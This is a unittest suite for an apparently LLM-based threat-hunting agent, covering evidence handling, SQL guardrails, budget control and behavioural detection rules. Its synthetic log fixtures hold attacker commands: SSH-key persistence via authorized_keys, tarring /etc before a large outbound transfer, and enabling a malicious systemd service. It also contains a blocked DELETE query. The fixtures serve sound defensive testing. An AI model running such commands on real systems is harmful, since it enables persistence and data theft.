            conn.execute("INSERT INTO logs VALUES ('pr-0003','dc-01',1200,'security','ad','4662','','','access 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','','','','','')")
            conn.execute("INSERT INTO logs VALUES ('pr-0004','wks-01',1300,'zeek_conn','conn','','','','','','','198.51.100.2','S0','')")
            conn.commit()
            conn.close()

            ev.register_evidence("pr-0001", host="wks-01", source="ecar", kind="start", summary="powershell Get-EventLog", status="confirmed")
            ev.register_evidence("pr-0002", host="wks-01", source="ecar", kind="load", summary="DLL sideloading version.dll in Downloads", status="confirmed")

            # 3. Risk diagnostics attaches benign_baseline_match for non-Tier1 benign cmd
            diag = compute_evidence_risk_diagnostics(udb, ev, {"isolated_ev_ids": []}, tier1_ev_ids=["E002"])
            self.assertTrue(diag["has_high_risk_non_tier1"])
            by_ev = {x["ev_id"]: x for x in diag["flagged_items"]}
            self.assertIn("benign_readonly_cmd", by_ev["E001"]["benign_baseline_match"])

            # 4. Overlapping TA inflation detection (TA0003 duplicates TA0005 sideloading anchor)
            ev.apply_patch_ops(
                op_id="op_ta_inf",
                actor="tactic_mapper",
                ops=[
                    {"op": "set_ta", "ta": "TA0005", "top_ev_ids": ["E002"], "reason": "sideload"},
                    {"op": "set_ta", "ta": "TA0003", "top_ev_ids": ["E002"], "reason": "overlap"},
                ],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            ta_warns = audit_ta_evidence_consistency(ev, udb)
            self.assertTrue(any(w["ta"] == "TA0003" and w["issue"] == "overlapping_ta_inflation" for w in ta_warns))
            ev.close()

            # 5. decode_security_semantics decodes AD 4662 DCSync GUID, Security EventID, Zeek conn_state, benign_baseline_hint
            sem = decode_security_semantics(udb, ls, physical_ids=["pr-0001", "pr-0003", "pr-0004"])
            items_by_did = {it["did"]: it["findings"] for it in sem["items"]}
            self.assertTrue(any(f["signal"] == "benign_baseline_hint" for f in items_by_did["pr-0001"]))
            self.assertTrue(any(f["signal"] == "ad_object_guid" and f["ta"] == "TA0006" for f in items_by_did["pr-0003"]))
            self.assertTrue(any(f["signal"] == "security_event_id" and f["event_id"] == "4662" for f in items_by_did["pr-0003"]))
            self.assertTrue(any(f["signal"] == "zeek_conn_state" and f["state"] == "S0" for f in items_by_did["pr-0004"]))

    def test_12_v17_review_bugfixes(self) -> None:
        from submission_agent import runner as runner_mod
        from submission_agent.evidence_store import EvidenceStore
        from submission_agent.incremental_predictor import build_and_validate_prediction
        from submission_agent.langgraph_agent import LangGraphThreatHunter
        from submission_agent.llm_client import CompetitionLLMClient
        from submission_agent.local_tools import LocalToolExecutor, ProvenanceGraph
        from submission_agent.log_store import ScenarioLogStore

        # 1. P1 #1: Default budget cap respects A-board 5 RMB limit and B-board 20 RMB limit
        self.assertLessEqual(runner_mod.AGENT_A_BOARD_MAX_COST_RMB, 5.0)
        self.assertLessEqual(runner_mod.AGENT_MAX_COST_RMB, 20.0)
        self.assertGreaterEqual(runner_mod.AGENT_MAX_COST_RMB, 15.0)

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls = ScenarioLogStore("v17_fix", idx_p, data_d)
            ev = EvidenceStore(root / "ev17.db", scenario_id="v17_fix", run_id="r17")

            # 2. P1 #2: Retracting the last confirmed evidence must NOT be resurrected via TA claims
            ev.apply_patch_ops(
                op_id="op_c1",
                actor="chain_investigator",
                ops=[
                    {"op": "confirm_ev", "ev_ids": ["pr-0001"], "reason": "init"},
                    {"op": "set_ta", "ta": "TA0002", "top_ev_ids": ["pr-0001"], "reason": "exec"},
                ],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            ev.apply_patch_ops(
                op_id="op_r1",
                actor="precision_auditor",
                ops=[{"op": "retract_ev", "ev_ids": ["pr-0001"], "reason": "benign"}],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            pred_after_retract, _ = build_and_validate_prediction(evidence_store=ev, log_store=ls)
            self.assertEqual(pred_after_retract["physical_id_set"], [])
            self.assertEqual(pred_after_retract["ta_physical_ids"], {})

            # 3. P1 #3 + P2 #5: SQL cache preserves case-sensitive literals & SELECT DISTINCT preserves projection
            udb = root / "u17.db"
            conn = sqlite3.connect(str(udb))
            conn.execute("CREATE TABLE logs (did TEXT, dhost TEXT, duid TEXT)")
            conn.execute("INSERT INTO logs VALUES ('pr-0001', 'wks-01', 'AbC')")
            conn.execute("INSERT INTO logs VALUES ('pr-0002', 'wks-01', 'abc')")
            conn.commit()
            conn.close()
            pg = ProvenanceGraph(None)
            ex = LocalToolExecutor(
                log_store=ls,
                evidence_store=ev,
                db_path=udb,
                provenance_graph=pg,
                available_columns=["did", "dhost", "duid"],
            )
            out1, _ = ex.execute("query_unified_sql", {"sql": "SELECT did FROM logs WHERE duid = 'AbC'"}, epoch=1, op_id="q1")
            out2, _ = ex.execute("query_unified_sql", {"sql": "SELECT did FROM logs WHERE duid = 'abc'"}, epoch=1, op_id="q2")
            r1 = json.loads(out1)
            r2 = json.loads(out2)
            self.assertFalse(r2.get("cache_hit", False))
            self.assertNotEqual(r1["rows"][0]["ev_id"], r2["rows"][0]["ev_id"])

            out_dist, _ = ex.execute("query_unified_sql", {"sql": "SELECT DISTINCT dhost FROM logs"}, epoch=1, op_id="q3")
            r_dist = json.loads(out_dist)
            self.assertEqual(r_dist["total_rows"], 1)
            self.assertEqual(r_dist["rows"], [{"dhost": "wks-01"}])

            # 4. P2 #4: Failed apply_patch_ops batch rolls back atomically (nothing leaks on later audit write)
            with self.assertRaises(ValueError):
                ev.apply_patch_ops(
                    op_id="op_bad_batch",
                    actor="chain_investigator",
                    ops=[
                        {"op": "confirm_ev", "ev_ids": ["pr-0002"], "reason": "should rollback"},
                        {"op": "add_step", "step_id": "S99", "order_idx": "not_an_int", "ev_ids": ["pr-0002"]},
                    ],
                    valid_did_checker=lambda d: d in ls.id_to_loc,
                )
            ev.log_audit("unrelated_event", {"ok": True})
            self.assertEqual(ev.list_evidence(status="confirmed", limit=None), [])
            ev.close()

            # 5. P2 #6: Expired deadline skips Stage 0 scans completely
            hunter0 = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(available_models=[]),
                workdir=root / "h0",
                run_id="r0",
                time_budget_seconds=0.0,
                deadline_monotonic=0.0,
            )
            st0 = hunter0.node_stage0({})
            self.assertEqual(st0["done_reason"], "deadline_exhausted_before_stage0")
            self.assertIsNone(hunter0.db_path)
            hunter0.evidence_store.close()

    def test_13_v19_rule_normalization_and_timeout_fixes(self) -> None:
        from unittest.mock import patch
        from submission_agent.langgraph_agent import LangGraphThreatHunter
        from submission_agent.llm_client import CompetitionLLMClient
        from submission_agent.log_store import ScenarioLogStore
        from submission_agent.unified_engine import UnifiedScanResult, UnifiedZircoliteEngine
        from submission_agent.zircolite_tool import ZircoliteRunResult

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            data_dir = root / "data"
            for rel, content in {
                "HOSTA/web_access.log": (
                    '198.51.100.5 - - [01/Jan/2024:00:00:10 +0000] "POST /upload.php HTTP/1.1" 200 123 "-" "curl/8.0"\n'
                ),
                "HOSTA/ecar.json": (
                    json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067215000,
                        "object": "PROCESS", "action": "CREATE",
                        "objectID": "proc-sh", "actorID": "proc-ng", "pid": "101", "ppid": "100",
                        "properties": {"image_path": "/bin/sh", "parent_image_path": "/usr/sbin/nginx", "command_line": "sh -c id"},
                    }) + "\n"
                    + json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067220000,
                        "object": "PROCESS", "action": "CREATE",
                        "objectID": "proc-tar", "actorID": "proc-sh", "pid": "102", "ppid": "101",
                        "properties": {"image_path": "/usr/bin/tar", "command_line": "tar czf /tmp/a.tgz /etc"},
                    }) + "\n"
                    + json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067225000,
                        "object": "FLOW", "action": "CONNECT",
                        "actorID": "proc-tar", "pid": "102",
                        "properties": {"src_ip": "10.0.0.10", "dst_ip": "203.0.113.50", "src_port": 55555, "dst_port": 443, "protocol": "tcp"},
                    }) + "\n"
                    + json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067230000,
                        "object": "FILE", "action": "READ",
                        "actorID": "proc-sh", "pid": "101",
                        "properties": {"file_path": "/etc/systemd/system/example.service"},
                    }) + "\n"
                    + json.dumps({
                        "hostname": "HOSTA", "timestamp_ms": 1704067235000,
                        "object": "FILE", "action": "WRITE",
                        "actorID": "proc-sh", "pid": "101",
                        "properties": {"file_path": "/etc/systemd/system/evil.service"},
                    }) + "\n"
                ),
                "HOSTA/bash_history/root.bash_history": (
                    "#1704067231\n"
                    "cat /etc/systemd/system/example.service\n"
                    "#1704067236\n"
                    "echo ssh-rsa AAA >> /root/.ssh/authorized_keys\n"
                ),
                "HOSTB/ecar.json": (
                    json.dumps({
                        "hostname": "HOSTB", "timestamp_ms": 1704067226000,
                        "object": "FLOW", "action": "CONNECT",
                        "actorID": "proc-b", "pid": "202",
                        "properties": {"src_ip": "10.0.0.20", "dst_ip": "203.0.113.60", "src_port": 55556, "dst_port": 443, "protocol": "tcp"},
                    }) + "\n"
                ),
                "NET1/conn.json": (
                    json.dumps({
                        "ts": 1704067228.0, "uid": "CexfilB",
                        "id.orig_h": "10.0.0.20", "id.resp_h": "203.0.113.60",
                        "id.orig_p": 55556, "id.resp_p": 443, "proto": "tcp",
                        "orig_bytes": 6000000, "resp_bytes": 1000, "conn_state": "SF",
                    }) + "\n"
                    + json.dumps({
                        "ts": 1704067229.0, "uid": "CexfilA",
                        "id.orig_h": "10.0.0.10", "id.resp_h": "203.0.113.50",
                        "id.orig_p": 55555, "id.resp_p": 443, "proto": "tcp",
                        "orig_bytes": 6000000, "resp_bytes": 1000, "conn_state": "SF",
                    }) + "\n"
                ),
                "DC1/windows_event_security.xml": (
                    "<Events>\n"
                    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>4662</EventID><TimeCreated SystemTime="2024-01-01T00:00:40Z"/><Computer>DC1.corp</Computer></System><EventData><Data Name="SubjectUserName">eviladmin</Data><Data Name="Properties">{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}</Data></EventData></Event>\n'
                    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>4624</EventID><TimeCreated SystemTime="2024-01-01T00:00:50Z"/><Computer>SRV1.corp</Computer></System><EventData><Data Name="TargetUserName">admin</Data><Data Name="LogonType">3</Data></EventData></Event>\n'
                    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Channel>Security</Channel><EventID>4697</EventID><TimeCreated SystemTime="2024-01-01T00:00:55Z"/><Computer>SRV1.corp</Computer></System><EventData><Data Name="ServiceName">EvilSvc</Data><Data Name="ServiceFileName">C:\\Temp\\service.exe</Data></EventData></Event>\n'
                    "</Events>\n"
                ),
            }.items():
                p = data_dir / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(content, encoding="utf-8")

            idx = {
                "pr-web": {"filepath": "data/HOSTA/web_access.log", "linenumber": 1},
                "pr-sh": {"filepath": "data/HOSTA/ecar.json", "linenumber": 1},
                "pr-tar": {"filepath": "data/HOSTA/ecar.json", "linenumber": 2},
                "pr-connA": {"filepath": "data/HOSTA/ecar.json", "linenumber": 3},
                "pr-read": {"filepath": "data/HOSTA/ecar.json", "linenumber": 4},
                "pr-write": {"filepath": "data/HOSTA/ecar.json", "linenumber": 5},
                "pr-cat": {"filepath": "data/HOSTA/bash_history/root.bash_history", "linenumber": 1},
                "pr-ssh": {"filepath": "data/HOSTA/bash_history/root.bash_history", "linenumber": 2},
                "pr-connB": {"filepath": "data/HOSTB/ecar.json", "linenumber": 1},
                "pr-zB": {"filepath": "data/NET1/conn.json", "linenumber": 1},
                "pr-zA": {"filepath": "data/NET1/conn.json", "linenumber": 2},
                "pr-4662": {"filepath": "data/DC1/windows_event_security.xml", "linenumber": 1},
                "pr-4624": {"filepath": "data/DC1/windows_event_security.xml", "linenumber": 2},
                "pr-4697": {"filepath": "data/DC1/windows_event_security.xml", "linenumber": 3},
            }
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")

            ls = ScenarioLogStore("v19_scen", idx_path, data_dir)
            eng = UnifiedZircoliteEngine(ls, root / "u")
            res = eng.run(skip_rules=True)
            self.assertIsNotNone(res.db_path)

            b_rules = {
                r["title"].split()[0]: r["rule"][0]
                for r in json.loads(
                    (Path(__file__).resolve().parent.parent / "rules" / "curated" / "behavioral_unified_rules.json").read_text(encoding="utf-8")
                )
            }
            conn = sqlite3.connect(str(res.db_path))
            conn.row_factory = sqlite3.Row
            try:
                def hit_ids(key: str) -> set[str]:
                    return {row["did"] for row in conn.execute(b_rules[key]).fetchall()}

                # B01: lowercase 'post' + '/usr/sbin/nginx' parent
                self.assertEqual(hit_ids("B01"), {"pr-web"})
                # B03: Security 4662 XML Properties preserved in dcmd
                self.assertEqual(hit_ids("B03"), {"pr-4662"})
                # B05: Security 4697 ServiceFileName in dimg
                self.assertEqual(hit_ids("B05"), {"pr-4697"})
                # B14: Host B upload must NOT match Host A tar; Host A upload MUST match
                self.assertEqual(hit_ids("B14"), {"pr-zA"})
                # B16: FILE/READ and 'cat' must NOT match; FILE/WRITE and '>> authorized_keys' MUST match
                self.assertEqual(hit_ids("B16"), {"pr-write", "pr-ssh"})
            finally:
                conn.close()

            # Stage 0 timeout boundary: <= 2s skips Stage 0 directly
            hunter2 = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(available_models=[]),
                workdir=root / "h2s",
                run_id="r2s",
                time_budget_seconds=1.9,
            )
            st2 = hunter2.node_stage0({})
            self.assertEqual(st2["done_reason"], "deadline_exhausted_before_stage0")
            self.assertIsNone(hunter2.db_path)
            hunter2.evidence_store.close()

            # Stage 0 timeout cap: when remaining=4.0s, timeouts passed to unified & sigma are strictly <= 3s (never 10s)
            recorded_timeouts: list[tuple[str, int]] = []

            def fake_unified_run(self_eng, timeout_seconds=180, skip_rules=False):
                recorded_timeouts.append(("unified", timeout_seconds))
                return UnifiedScanResult(db_path=res.db_path)

            def fake_sigma_scan(self_zr, **kwargs):
                recorded_timeouts.append(("sigma", kwargs.get("timeout_seconds")))
                return ZircoliteRunResult()

            hunter4 = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(available_models=[]),
                workdir=root / "h4s",
                run_id="r4s",
                time_budget_seconds=4.0,
            )
            with patch.object(UnifiedZircoliteEngine, "run", fake_unified_run), \
                 patch("submission_agent.langgraph_agent.ZircoliteRunner.scan", fake_sigma_scan):
                hunter4.node_stage0({})
            hunter4.evidence_store.close()
            self.assertEqual(len(recorded_timeouts), 2)
            for name, tout in recorded_timeouts:
                self.assertLessEqual(tout, 3, f"{name} timeout {tout} exceeded remaining budget")
                self.assertGreaterEqual(tout, 1)

    def test_14_v23_unshackled_workflow_and_v19_rules(self) -> None:
        from types import SimpleNamespace
        from unittest.mock import patch
        from submission_agent.budget_ledger import BudgetLedger
        from submission_agent.context_builder import build_chain_investigator_initial_message
        from submission_agent.langgraph_agent import LangGraphThreatHunter
        from submission_agent.log_store import ScenarioLogStore

        b_rules = {
            r["title"].split()[0]: r["rule"][0]
            for r in json.loads(
                (Path(__file__).resolve().parent.parent / "rules" / "curated" / "behavioral_unified_rules.json").read_text(encoding="utf-8")
            )
        }
        self.assertEqual(len(b_rules), 28)

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            # 1. Exact v19 rules: B16 matches chained cp to systemd service while ignoring read-only cat
            db = root / "v23_rules.db"
            conn = sqlite3.connect(str(db))
            conn.row_factory = sqlite3.Row
            conn.execute(
                "CREATE TABLE logs (did TEXT, dsource TEXT, dhost TEXT, dkind TEXT, deid TEXT, dimg TEXT, dparent TEXT, dcmd TEXT, dfile TEXT, dsrcip TEXT, dorigbytes TEXT, drespbytes TEXT, dms INTEGER)"
            )
            conn.execute("INSERT INTO logs VALUES ('b16_cat','bash_history','lnx1','bash','','','','cat /etc/systemd/system/example.service','','','','',13100)")
            conn.execute("INSERT INTO logs VALUES ('b16_chain','bash_history','lnx1','bash','','','','cp /tmp/evil.service /etc/systemd/system/evil.service && systemctl enable evil','','','','',13200)")
            conn.commit()
            try:
                self.assertEqual({r["did"] for r in conn.execute(b_rules["B16"]).fetchall()}, {"b16_chain"})
            finally:
                conn.close()

            # 2. Single-model flagship-only budget downgrade (0.0736 RMB remaining: 4096 fails, 2048 succeeds on glm-5.3)
            ledger_s = BudgetLedger(root / "ls.db", run_id="r23s", hard_limit_rmb=0.08, mode="global", total_scenarios=1)
            client_s = CompetitionLLMClient(
                base_url="http://localhost:9999/v1",
                api_key="test",
                available_models=["glm-5.3"],
                budget_ledger=ledger_s,
            )
            seen_calls: list[tuple[str, int]] = []

            class DummyCompletions:
                def create(self, **kwargs):
                    seen_calls.append((kwargs["model"], kwargs["max_tokens"]))
                    return SimpleNamespace(
                        choices=[SimpleNamespace(finish_reason="stop", message=SimpleNamespace(content="ok", tool_calls=[]))],
                        usage=SimpleNamespace(prompt_tokens=100, completion_tokens=20),
                    )

            with patch.object(client_s, "_get_client", return_value=SimpleNamespace(chat=SimpleNamespace(completions=DummyCompletions()))):
                client_s.chat_completion(
                    messages=[{"role": "user", "content": "hi" * 200}],
                    max_tokens=4096,
                    role="precision_auditor",
                    scenario_id="s1",
                )
            self.assertEqual(seen_calls, [("glm-5.3", 2048)])
            ledger_s.close()

            # Multi-model tight budget (0.04 RMB) steps down gracefully to deepseek-v4.1-flash
            ledger_m = BudgetLedger(root / "lm.db", run_id="r23m", hard_limit_rmb=0.04, mode="global", total_scenarios=1)
            client_m = CompetitionLLMClient(
                base_url="http://localhost:9999/v1",
                api_key="test",
                available_models=["glm-5.3", "deepseek-v4.1-flash", "hy4-flash"],
                budget_ledger=ledger_m,
            )
            seen_m: list[str] = []

            class DummyCompletionsM:
                def create(self, **kwargs):
                    seen_m.append(kwargs["model"])
                    return SimpleNamespace(
                        choices=[SimpleNamespace(finish_reason="stop", message=SimpleNamespace(content="ok", tool_calls=[]))],
                        usage=SimpleNamespace(prompt_tokens=100, completion_tokens=20),
                    )

            with patch.object(client_m, "_get_client", return_value=SimpleNamespace(chat=SimpleNamespace(completions=DummyCompletionsM()))):
                client_m.chat_completion(
                    messages=[{"role": "user", "content": "hi" * 200}],
                    max_tokens=4096,
                    role="precision_auditor",
                    scenario_id="s1",
                )
            self.assertEqual(seen_m, ["deepseek-v4.1-flash"])
            ledger_m.close()

            # 3. Partial B-rule Tier-1 hit must NOT skip investigation; A-series clean Tier-1 hit MAY skip
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls = ScenarioLogStore("v23_scen", idx_p, data_d)
            hunter = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(base_url="http://localhost:9999/v1", api_key="test", available_models=["glm-5.3", "deepseek-v4.1-flash"]),
                workdir=root / "h23",
                run_id="r23_skip",
                max_turns=20,
            )
            hunter.executor = SimpleNamespace()
            hunter.stage0_profile = {"tier1_pre_confirmed": [{"rule": "B14"}], "pre_confirmed_count": 1}
            hunter._tier1_ev_ids = ["E001"]
            hunter._has_a_series_tier1 = False

            triage_resp = SimpleNamespace(
                choices=[SimpleNamespace(finish_reason="tool_calls", message=SimpleNamespace(
                    content="",
                    tool_calls=[SimpleNamespace(id="tc1", function=SimpleNamespace(
                        name="submit_triage_brief",
                        arguments=json.dumps({
                            "anchor_ev_ids": ["E001"],
                            "suspected_hosts": ["WKS-01"],
                            "tier1_clean_only": True,
                            "attack_hypothesis": "Browser delivery -> sideload -> C2",
                            "background_noise_notes": "Ignore kb_update.exe",
                        }),
                    ))],
                ))],
                usage=None,
            )
            with patch.object(hunter.llm_client, "chat_completion", return_value=triage_resp):
                st_b = hunter.node_triage_scout({})
            self.assertFalse(st_b["skip_investigation"])

            # Verify triage brief fields are forwarded cleanly to Chain Investigator
            ci_init = build_chain_investigator_initial_message(hunter.stage0_profile, st_b["triage_brief"])
            self.assertIn("WKS-01", ci_init)
            self.assertIn("Browser delivery -> sideload -> C2", ci_init)
            self.assertIn("Ignore kb_update.exe", ci_init)

            hunter._has_a_series_tier1 = True
            with patch.object(hunter.llm_client, "chat_completion", return_value=triage_resp):
                st_a = hunter.node_triage_scout({})
            self.assertTrue(st_a["skip_investigation"])

            # 4. node_core_hunter allows 3 text-only reasoning nudges and stops on the 4th
            text_resp = SimpleNamespace(
                choices=[SimpleNamespace(finish_reason="stop", message=SimpleNamespace(content="thinking...", tool_calls=[]))],
                usage=None,
            )
            with patch.object(hunter.llm_client, "chat_completion", return_value=text_resp):
                st_loop = {"messages": [], "turn_idx": 0, "max_turns": 20}
                for expected_turn in (1, 2, 3):
                    r_nudge = hunter.node_core_hunter(st_loop)
                    self.assertFalse(r_nudge["finish_requested"])
                    self.assertEqual(r_nudge["last_finish_reason"], "text_nudge")
                    self.assertEqual(r_nudge["turn_idx"], expected_turn)
                    self.assertEqual(hunter.route_after_hunter(r_nudge), "cache_preserving_context")
                    st_loop = {"messages": r_nudge["messages"], "turn_idx": r_nudge["turn_idx"], "max_turns": 20}
                r_stop = hunter.node_core_hunter(st_loop)
                self.assertTrue(r_stop["finish_requested"])

            # 5. Roles 1/3/4 recover from a text-only turn instead of immediately breaking
            with patch.object(hunter.llm_client, "chat_completion", side_effect=[text_resp, triage_resp]):
                st_triage_rec = hunter.node_triage_scout({})
                self.assertEqual(st_triage_rec["triage_brief"]["anchor_ev_ids"], ["E001"])

            hunter.evidence_store.register_evidence("pr-0001", host="WKS-01", status="confirmed", provenance_ref="STAGE0_T1")
            hunter._tier1_ev_ids = ["E001"]
            hunter._tier1_ta_map = {"TA0005": ["E001"]}
            hunter.evidence_store.apply_patch_ops(
                op_id="op_t1_v23",
                actor="stage0_baseline",
                ops=[{"op": "set_ta", "ta": "TA0005", "top_ev_ids": ["E001"]}],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            crit_resp = SimpleNamespace(
                choices=[SimpleNamespace(finish_reason="tool_calls", message=SimpleNamespace(
                    content="",
                    tool_calls=[SimpleNamespace(id="c_rec", function=SimpleNamespace(
                        name="update_prediction_patch",
                        arguments=json.dumps({"ops": [{"op": "confirm_ev", "ev_ids": ["pr-0002"], "reason": "verified"}], "finish": True}),
                    ))],
                ))],
                usage=None,
            )
            with patch.object(hunter.llm_client, "chat_completion", side_effect=[text_resp, crit_resp]):
                c_out = hunter.node_independent_critic({})
                self.assertEqual(len(c_out["pending_critic_ops"]), 1)

            ta_resp = SimpleNamespace(
                choices=[SimpleNamespace(finish_reason="tool_calls", message=SimpleNamespace(
                    content="",
                    tool_calls=[SimpleNamespace(id="ta_rec", function=SimpleNamespace(
                        name="update_prediction_patch",
                        arguments=json.dumps({"ops": [{"op": "set_ta", "ta": "TA0011", "top_ev_ids": ["E001"]}], "finish": True}),
                    ))],
                ))],
                usage=None,
            )
            with patch.object(hunter.llm_client, "chat_completion", side_effect=[text_resp, ta_resp]):
                ta_out = hunter.node_tactic_mapper({})
                self.assertEqual(len(ta_out["pending_tactic_ops"]), 1)

            # 6. Critic and Tactic Mapper gates trigger on non-skipped scenarios even without Tier-1 drift
            cg = hunter.node_critic_gate({"skip_investigation": False})
            self.assertTrue(cg["critic_triggered"])
            tg = hunter.node_tactic_mapper_gate({"skip_investigation": False})
            self.assertTrue(tg["tactic_triggered"])

            # 7. v24: high reasoning passes through when max_tokens >= 6144, clamps to low when < 6144; read_tool_result paginates twins
            seen_efforts: list[str | None] = []

            class DummyCompletionsEffort:
                def create(self, **kwargs):
                    seen_efforts.append((kwargs.get("extra_body") or {}).get("reasoning_effort"))
                    return SimpleNamespace(
                        choices=[SimpleNamespace(finish_reason="stop", message=SimpleNamespace(content="ok", tool_calls=[]))],
                        usage=SimpleNamespace(prompt_tokens=50, completion_tokens=10),
                    )

            with patch.object(hunter.llm_client, "_get_client", return_value=SimpleNamespace(chat=SimpleNamespace(completions=DummyCompletionsEffort()))):
                hunter.llm_client.chat_completion(messages=[{"role": "user", "content": "hi"}], max_tokens=8192, role="chain_investigator")
                hunter.llm_client.chat_completion(messages=[{"role": "user", "content": "hi"}], max_tokens=2048, role="chain_investigator")
            self.assertEqual(seen_efforts, ["high", "low"])

            ref_twins = hunter.evidence_store.save_tool_run(
                tool_name="expand_exact_corroboration",
                args={"ids": ["E001"]},
                query_fingerprint="fp_twins_v24",
                total_rows=2,
                summary={"count": 2},
                full_payload={"twins": [{"ev_id": "E001"}, {"ev_id": "E002"}], "count": 2},
                op_id="op_twins_v24",
                epoch=1,
            )
            twin_page = hunter.evidence_store.read_tool_result(ref_twins, page=1, page_size=1)
            self.assertEqual(twin_page["filtered_total"], 2)
            self.assertEqual(twin_page["items"], [{"ev_id": "E001"}])

            # 8. v26 fixes: lookup_tactic_guidance, SQL literal/ev_id fixes, precision_auditor non-TA guardrail, final-turn recovery grace, trace_lateral_movement
            from submission_agent.attack_kb import lookup_tactic_guidance
            from submission_agent.local_tools import LocalToolExecutor, ProvenanceGraph, get_adjudicator_tool_schemas

            g_ta = lookup_tactic_guidance("TA0003 Persistence")
            self.assertIn("TA0003", g_ta)
            self.assertNotIn("note", g_ta)

            # Adjudicator schema must NOT expose remove_ta or set_ta
            adj_patch = next(t for t in get_adjudicator_tool_schemas() if t["function"]["name"] == "update_prediction_patch")
            self.assertEqual(adj_patch["function"]["parameters"]["properties"]["ops"]["items"]["properties"]["op"]["enum"], ["confirm_ev", "retract_ev", "add_step"])

            # precision_auditor runtime guardrail filters out remove_ta/set_ta
            crit_ta_resp = SimpleNamespace(
                choices=[SimpleNamespace(finish_reason="tool_calls", message=SimpleNamespace(
                    content="",
                    tool_calls=[SimpleNamespace(id="c_ta_block", function=SimpleNamespace(
                        name="update_prediction_patch",
                        arguments=json.dumps({
                            "ops": [
                                {"op": "remove_ta", "ta": "TA0005", "reason": "disallowed"},
                                {"op": "confirm_ev", "ev_ids": ["pr-0002"], "reason": "allowed"},
                            ],
                            "finish": True,
                        }),
                    ))],
                ))],
                usage=None,
            )
            with patch.object(hunter.llm_client, "chat_completion", return_value=crit_ta_resp):
                c_filt = hunter.node_independent_critic({})
                self.assertEqual([o["op"] for o in c_filt["pending_critic_ops"]], ["confirm_ev"])

            # Final-turn parse_error/length recovery gets 1 grace turn in route_loop_gate
            self.assertEqual(
                hunter.route_loop_gate({"turn_idx": 14, "max_turns": 14, "last_finish_reason": "recovered", "truncation_retries": 1}),
                "cache_preserving_context",
            )
            self.assertEqual(
                hunter.route_loop_gate({"turn_idx": 15, "max_turns": 14, "last_finish_reason": "recovered", "truncation_retries": 1}),
                "critic_on_demand_gate",
            )

            # _exec_sql literal 'create' & SELECT ev_id + trace_lateral_movement summary
            sql_db = root / "v26_sql.db"
            sconn = sqlite3.connect(str(sql_db))
            sconn.execute("CREATE TABLE logs (did TEXT, dhost TEXT, dsource TEXT, dkind TEXT, duser TEXT, dlogontype TEXT, dsrcip TEXT, ddstip TEXT, ddport TEXT, dimg TEXT, dms INTEGER)")
            sconn.execute("INSERT INTO logs VALUES ('pr-0001','web-01','ecar','create','alice','10','10.0.0.5','10.0.0.9','3389','mstsc.exe',1000)")
            sconn.execute("INSERT INTO logs VALUES ('pr-0002','web-01','security','login','alice','10','10.0.0.5','','','',2000)")
            sconn.commit()
            sconn.close()
            ex26 = LocalToolExecutor(db_path=sql_db, log_store=ls, evidence_store=hunter.evidence_store, provenance_graph=ProvenanceGraph(sql_db), available_columns=["did", "dhost", "dsource", "dkind", "duser", "dlogontype", "dsrcip", "ddstip", "ddport", "dimg", "dms"])
            res_sql, eff_sql = ex26.execute("query_unified_sql", {"sql": "SELECT ev_id, dhost FROM logs WHERE dkind IN ('start', 'create')"}, epoch=1, op_id="op_sql26")
            self.assertNotIn("error", json.loads(res_sql))
            self.assertEqual(eff_sql["total_rows"], 1)
            res_del, _ = ex26.execute("query_unified_sql", {"sql": "WITH x AS (SELECT 1) DELETE FROM logs"}, epoch=1, op_id="op_del26")
            self.assertIn("forbidden", json.loads(res_del)["error"])
            res_lat, eff_lat = ex26.execute("trace_lateral_movement", {"entity": "alice"}, epoch=1, op_id="op_lat26")
            lat_obj = json.loads(res_lat)
            self.assertGreater(eff_lat["total_rows"], 0)
            self.assertFalse(eff_lat["truncated"])
            self.assertTrue(lat_obj["edges"][0]["ev_id"].startswith("E"))
            hunter.evidence_store.close()


if __name__ == "__main__":
    unittest.main(verbosity=2)
